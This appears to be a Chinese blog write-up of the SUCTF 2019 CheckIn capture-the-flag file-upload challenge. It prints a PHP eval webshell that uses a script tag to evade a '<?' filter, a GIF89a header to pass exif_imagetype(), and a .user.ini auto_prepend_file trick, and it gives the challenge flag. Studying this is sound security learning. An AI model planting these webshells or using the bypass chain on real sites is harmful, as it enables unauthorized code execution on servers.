+++
title = '[SUCTF 2019]CheckIn 文件上传'
date = 2026-12-21T20:38:00+08:00
draft = false
categories = ['学习笔记', 'CTFwriteup']
summary = 'SUCTF 2019 的一道文件上传题：一句话木马里的 <? 被过滤，换成 script 标签绕过；补上 GIF89a 文件头又能通过图片检测。黑名单拦住了 .phtml、.php7 等后缀，于是用 .user.ini 的 auto_prepend_file 让 index.php 自动包含图片马，最后用蚁剑连接拿到 flag。'
showToc = true
+++

## 上传点与内容过滤

打开题目页面，只有简简单单一个上传点（Upload Labs），要求上传图片：

![题目首页 Upload Labs 上传表单，提交后页面提示内容中含有非法字符](/images/posts/suctf2019-checkin/01-upload-php-filter.png)

先按常规套路在 txt 里写一个一句话木马：

```php
<?php @eval($_POST['123']); ?>
```

尝试上传，发现 `<?` 直接被拦截了，页面提示 `<? in contents!`。

既然过滤的是 `<?` 这两个字符，那就换一种 PHP 标签写法，用 `<script language='php'>` 代替：

```php
<script language='php'>eval($_POST['123']);</script>
```

换用带 script 标签的一句话后成功绕开内容过滤，但页面又提示 `exif_imagetype:not image!`——现在要求我们上传的确实是图片。那接下来就尝试更换文件后缀。

![上传非图片内容时页面提示 exif_imagetype:not image!](/images/posts/suctf2019-checkin/02-script-tag-payload-exif.png)

## 加 GIF89a 文件头

只改后缀还是不行，`exif_imagetype()` 会检查文件内容。那我们尝试在木马开头加上 `GIF89a`，试试能不能绕过：

```text
GIF89a
<script language='php'>eval($_POST['123']);</script>
```

![在一句话木马前加上 GIF89a 文件头](/images/posts/suctf2019-checkin/03-gif89a-shell-code.png)

把它保存成 `test.png` 上传，成功提交，页面上能看到上传目录里已经多了 `test.png`：

![加上 GIF89a 后 test.png 上传成功，返回上传目录与文件列表](/images/posts/suctf2019-checkin/04-test-png-upload-success.png)

> 这里绕过的是 `exif_imagetype()`：它读到开头的 `GIF89a` 就判定这是 GIF 图片，不再检查后面的内容。

## 换后缀被黑名单拦住

不过现在上传的是 `.png` 文件，PHP 并不会解析里面的一句话木马。需要把后缀换成 PHP 会解析的，比如 `.phtml`。

把 Burp Suite 抓到的上传请求里的 `filename` 改成 `test.phtml` 重放：

![Burp Suite 抓包：把 filename 改为 test.phtml 重放，响应提示 illegal suffix!](/images/posts/suctf2019-checkin/05-burp-phtml-illegal-suffix.png)

结果返回 `illegal suffix!`。再依次尝试 `php7`、`pht`、`phar` 等相关后缀，发现都会提示 `illegal suffix!`（非法后缀），走不通。

## 换思路：.user.ini

这时注意到 Wappalyzer 告诉我们这个服务器是 Nginx，编程语言也识别出了 PHP；再加上前面上传成功后页面直接给出了目录并列出 `index.php`，于是优先考虑 `.user.ini`。

![Wappalyzer 显示 Web 服务器为 Nginx，编程语言为 PHP](/images/posts/suctf2019-checkin/06-wappalyzer-nginx-php.png)

（`.user.ini` 的具体介绍之后会单出一节，这里先理解用法：这是 PHP 每次处理文件时都会去寻找的配置规则，我们需要一个可以正常打开的 PHP 文件，`.user.ini` 可以让这个 PHP 文件每次运行时都带上我们的 png 文件。）

我们写一个叫做 `.user.ini` 的文件，同样记得带上 `GIF89a` 前缀来绕过检测——它无需改成 `.png` 文件也能上传，只要有 `GIF89a` 头即可：

```ini
GIF89a
auto_prepend_file=shell.png
```

![.user.ini 的内容：GIF89a 文件头加 auto_prepend_file=shell.png](/images/posts/suctf2019-checkin/07-user-ini-content.png)

上传成功后，文件列表里出现了 `.user.ini`：

![.user.ini 上传成功，与 index.php 位于同一目录](/images/posts/suctf2019-checkin/08-user-ini-upload-success.png)

## 上传图片马 shell.png

接着在 `shell.png` 文件里也加入一句话木马：

```text
GIF89a
<script language='php'>eval($_POST['123']);</script>
```

![shell.png 的内容：GIF89a 文件头加 script 标签的一句话木马](/images/posts/suctf2019-checkin/09-shell-png-content.png)

提交 `shell.png`，上传成功。此时 `.user.ini` 和 `shell.png` 在同一个目录下——这很重要，因为 `.user.ini` 只能管本目录：

![shell.png 上传成功，同目录下已有 .user.ini 与 index.php](/images/posts/suctf2019-checkin/10-shell-png-upload-success.png)

## 蚁剑连接拿 flag

现在只要访问同目录下的 `index.php`，`.user.ini` 里的 `auto_prepend_file=shell.png` 就会让 PHP 先自动包含 `shell.png`，图片里的一句话木马随之执行。

在蚁剑里连接已知的 PHP 文件（本题中是 `index.php`），密码就是 `shell.png` 中一句话木马的密码：

```text
https://<靶机地址>/<提交成功后给出的 your dir 地址>/index.php
```

连接成功后在根目录下找到 `flag`：

```text
CTF2{c3e97394-13a4-4f18-82f0-ae1461067544}
```

## 小结

- `<?` 被过滤时，可以用 `<script language='php'>` 这种写法代替；
- `exif_imagetype()` 只看文件头，加上 `GIF89a` 就能伪装成图片；
- 后缀黑名单拦住了 `.phtml`、`.php7`、`.pht`、`.phar` 时，可以换用 `.user.ini`，靠 `auto_prepend_file` 让同目录的 PHP 文件自动包含图片马；
- `.user.ini` 只对所在目录生效，所以要和目标 PHP 文件、图片马放在同一个目录。
